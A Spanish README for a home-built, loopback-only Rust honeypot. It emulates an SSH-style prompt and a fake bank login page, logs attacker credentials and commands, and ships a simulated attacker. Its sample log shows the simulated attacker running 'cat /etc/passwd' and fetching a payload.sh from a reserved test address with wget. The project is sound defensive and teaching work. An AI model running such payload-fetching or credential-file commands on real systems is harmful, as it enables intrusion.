# Honeypot casero

[![CI](https://github.com/runer0101/honeypot-casero/actions/workflows/ci.yml/badge.svg)](https://github.com/runer0101/honeypot-casero/actions/workflows/ci.yml)
[![Licencia](https://img.shields.io/badge/licencia-MIT-1e7a45?style=flat-square)](LICENSE)

Herramienta de seguridad para observar a un atacante: una **trampa** que parece un
servicio real, deja entrar al atacante y **graba todo lo que hace**.

- Rust, **cero dependencias externas**: solo la biblioteca estándar, sin dependencias
  que instalar ni que mantener al día
- Trampa tipo SSH (banner, `login:`, `Password:` y shell falso) y trampa web de login
- Registro en JSONL, un objeto por línea, con hora exacta
- Visor para leer el registro como texto, y un atacante simulado para la demostración

El proyecto hermano es [`analizador-phishing`](https://github.com/runer0101/analizador-phishing): un detector de
enlaces de phishing que **no visita los enlaces** —y, cuando hace falta saber a dónde lleva,
un inspector que los abre dentro de una jaula—, con su demo en vivo en el navegador
(<https://runer0101.github.io/analizador-phishing/>), donde el análisis ocurre en el
equipo del visitante. La trampa, en cambio, es una herramienta de terminal: necesita
sockets reales, así que **no tiene versión web** y se demuestra en un laboratorio local
con `scripts/demo.sh`.

## Requisitos

Para **usar** el binario descargado no hay que instalar nada: solo `libc`, que ya está en
cualquier Linux, macOS o Windows. Sin Python, sin Docker, sin red.

Para **compilarlo desde el código** hace falta Rust 1.74 o superior, y nada más.

```bash
git clone https://github.com/runer0101/honeypot-casero.git
cd honeypot-casero
cargo build --release
```

El binario queda en `target/release/honeypot` y funciona sin internet.

También hay versiones ya compiladas en la [release v0.4.0](https://github.com/runer0101/honeypot-casero/releases/tag/v0.4.0):

| Sistema | Archivo |
| --- | --- |
| Linux x86-64 | `honeypot-linux-x86_64` |
| Linux ARM64 | `honeypot-linux-aarch64` |
| macOS Intel | `honeypot-macos-x86_64` |
| macOS Apple Silicon | `honeypot-macos-aarch64` |
| Windows x86-64 | `honeypot-windows-x86_64.exe` |

En Linux y macOS hay que darle permiso de ejecución: `chmod +x honeypot-linux-x86_64`.

## Uso

```bash
# Levantar las dos trampas en loopback
target/release/honeypot serve --bind 127.0.0.1 --ssh-port 2222 --http-port 8080 --log logs/honeypot.jsonl

# El atacante simulado (solo se conecta a loopback)
target/release/honeypot attack --target 127.0.0.1:2222

# El registro en texto legible
target/release/honeypot show --log logs/honeypot.jsonl

# El registro en JSON
target/release/honeypot show --log logs/honeypot.jsonl --json
```

Así se ve el visor después de una sesión del atacante simulado: credenciales probadas,
órdenes ejecutadas y descargas intentadas.

![El visor del honeypot en la terminal](docs/captura-visor.png)

Demostración completa en un comando:

```bash
scripts/demo.sh
```

## Qué hace la trampa

**Trampa tipo SSH** (puerto 2222 por defecto). Es una **emulación de banner y prompt en
texto**, no un servidor SSH real: un `ssh` de verdad no entra. Al conectar:

1. Anuncia `SSH-2.0-OpenSSH_9.6 Ubuntu-3ubuntu13`.
2. Pide `login:` y `Password:`, y registra cada intento con usuario y contraseña.
3. **Rechaza las dos primeras credenciales y acepta la tercera.** Un honeypot no es una
   barrera: es una cámara. Si bloqueara al atacante no sabríamos qué viene después.
4. Entrega un shell falso (`root@victima:~# `) que responde a `uname -a`, `whoami`, `id`,
   `ls`, `cat /etc/passwd`, `pwd`, `wget`/`curl` y `exit`. Todas las órdenes quedan
   registradas. Una descarga simulada deja el mensaje real de `wget` (`Saving to: ...`,
   `200 OK`) y se anota el archivo, los bytes y la herramienta.
5. **Límites de sesión**: máximo 10 credenciales por sesión, 5 minutos de sesión
   (tope absoluto) y línea de 8 KiB como máximo: una línea más larga cierra la sesión.
   Si el atacante se pasa o se queda callado, la sesión se cierra y queda anotado
   (`limite_intentos`, `sesion_timeout`).

**Trampa web** (puerto 8080 por defecto). `GET /` devuelve un login falso de banco; el
`POST /login` registra usuario y contraseña y responde siempre «Sesión iniciada»: **no
autentica a nadie** y no da acceso a ningún recurso real.

**Límite de conexiones** (las dos trampas). Cada trampa atiende como máximo **32**
conexiones simultáneas (`MAX_CONEXIONES_SIMULTANEAS` en `src/trap.rs`). Al llegar al
tope, las conexiones nuevas se cierran en el bucle de aceptación y el intento queda
anotado (`limite_conexiones`), sin crear otro hilo; en cuanto una sesión termina, su
cupo se libera. Por debajo del tope el comportamiento no cambia.

## El registro

JSONL: un objeto JSON por línea, con `ts` (ISO-8601 UTC), `service`, `event`, `peer`,
`session` y los campos del evento (`user`, `password`, `command`, `url`, `status`).

```
Sesión 1 · ssh · 127.0.0.1:47956 · 14 eventos · 0s
  Credenciales: root/123456 (denied) · root/admin (denied) · root/toor (accepted)
  Órdenes (7): uname -a; whoami; id; ls; cat /etc/passwd; wget http://198.51.100.7/payload.sh; exit
  Descargas: http://198.51.100.7/payload.sh
```

El visor además agrega **estadísticas** de todas las sesiones: cuántas hubo, cuántos
intentos de acceso, cuántas órdenes, cuántas descargas, cuántos clics en la web, cuántas IP
distintas, los usuarios más intentados y las órdenes más usadas.

En crudo:

```json
{"ts":"2026-11-20T23:42:59Z","service":"ssh","event":"login_attempt","peer":"127.0.0.1:47956","session":"s-1","user":"root","password":"123456","result":"denied"}
```

## Guardas de seguridad

- `serve` **solo** acepta direcciones de loopback (`127.0.0.1` o `::1`). No hay bandera
  para saltarse la guarda: el programa se niega con un mensaje explícito.
- **No está diseñada para exponerse a internet.** El bind en loopback es una guarda de
  laboratorio, no una invitación a publicarla detrás de un proxy inverso o un reenvío de
  puertos; ese uso queda fuera del diseño y del [modelo de amenazas](docs/MODELO-DE-AMENAZAS.md).
- `attack` también solo se conecta a loopback: este material se usa contra el laboratorio
  propio, nunca contra terceros.
- El «atacante» de la demostración es un script del propio proyecto (bucle cerrado).
- Las credenciales de la demo son sintéticas y la dirección de descarga pertenece al rango
  reservado de pruebas `198.51.100.0/24` (RFC 5737): nunca se resuelve ni se contacta.

### Endurecimiento de la v0.3.0: dos problemas reales corregidos

La revisión de seguridad que llevó a la v0.3.0 encontró dos problemas que hoy están
corregidos y cubiertos por pruebas:

- **Agotamiento de memoria por una línea sin salto de línea.** Antes la cadena podía crecer
  sin límite; ahora una línea de más de 8 KiB cierra la sesión y queda anotada
  (`linea_demasiada_larga`), y en la trampa web un cuerpo de más de 4 KiB se rechaza con
  `413` en vez de truncarse en silencio (`src/trap.rs`, `tests/integration.rs`).
- **Conexiones que bloqueaban hilos.** Cada trampa atiende como máximo **32 conexiones
  simultáneas** con un cupo RAII; al llenarse, la conexión sobrante se cierra en el bucle de
  aceptación y se anota (`limite_conexiones`) **sin crear otro hilo**. Además la sesión tiene
  un tope absoluto de 5 minutos y timeouts de lectura/escritura, para que un cliente lento o
  que no lee no retenga el hilo (`src/trap.rs`, `tests/integration.rs`, `docs/Q-A.md`).

El análisis completo y las decisiones con sus pruebas están en
[docs/MODELO-DE-AMENAZAS.md](docs/MODELO-DE-AMENAZAS.md) y
[docs/DECISIONES.md](docs/DECISIONES.md).

## Estructura

```
honeypot-casero/
├── src/
│   ├── lib.rs        # módulos del proyecto
│   ├── log.rs        # eventos, log JSONL y marcas de tiempo
│   ├── shell.rs      # el shell falso
│   ├── trap.rs       # trampa tipo SSH y trampa web
│   ├── viewer.rs     # resumen legible del registro
│   └── attack.rs     # el atacante simulado
├── tests/
│   ├── integration.rs  # sesión completa contra la trampa real
│   └── registro.rs     # rotación y lectura del registro
├── .github/workflows/
│   ├── ci.yml        # formato, lints y pruebas en cada push
│   └── release.yml   # binarios de Linux, macOS y Windows en cada tag
├── docs/
│   ├── MODELO-DE-AMENAZAS.md  # alcance, activos, amenazas y riesgos residuales
│   ├── DECISIONES.md          # decisiones de código y pruebas que las fijan
│   ├── DEMO.md                # plan de demo en vivo y plan B
│   ├── Q-A.md                 # preguntas del jurado y respuestas
│   └── captura-visor.png      # captura real del visor
└── scripts/demo.sh   # la demostración del honeypot en un comando
```

## Verificación

```bash
cargo test                                              # todas las pruebas
cargo clippy --all-targets -- -D warnings
cargo fmt -- --check
```

Las pruebas levantan la trampa en un puerto efímero de loopback, conducen una sesión
completa y comprueban que cada orden del atacante queda emparejada con su respuesta.

## Aviso legal

Material para un laboratorio controlado y **autorizado**. Todo corre en `127.0.0.1`, las
credenciales son inventadas y ninguna trampa toca sistemas de terceros.

### Si quiere usarlo en su empresa

Un honeypot en una red corporativa captura datos de quien se conecta: direcciones IP,
horas y credenciales que prueba. Antes de ponerlo en producción hacen falta cuatro cosas
por escrito:

1. **Autorización** del responsable de la red y de la dirección, con el alcance exacto:
   qué direcciones, qué puertos y qué periodo.
2. **Aviso** a quien corresponda según la normativa aplicable: la información a los
   empleados y la base jurídica del tratamiento allí donde se despliegue, y la normativa de
   protección de datos personales vigente en su país.
3. **Conservación corta** del registro, con un plazo definido y acceso restringido.
4. **Un responsable** con nombre que pueda responder de lo registrado.

Esta herramienta escucha solo en loopback y **no está diseñada para exponerse a internet**
ni para una red corporativa: es un laboratorio para ver cómo se comporta un ataque.
Convertirla en un sensor de producción es otro proyecto, con esas cuatro cosas resueltas.
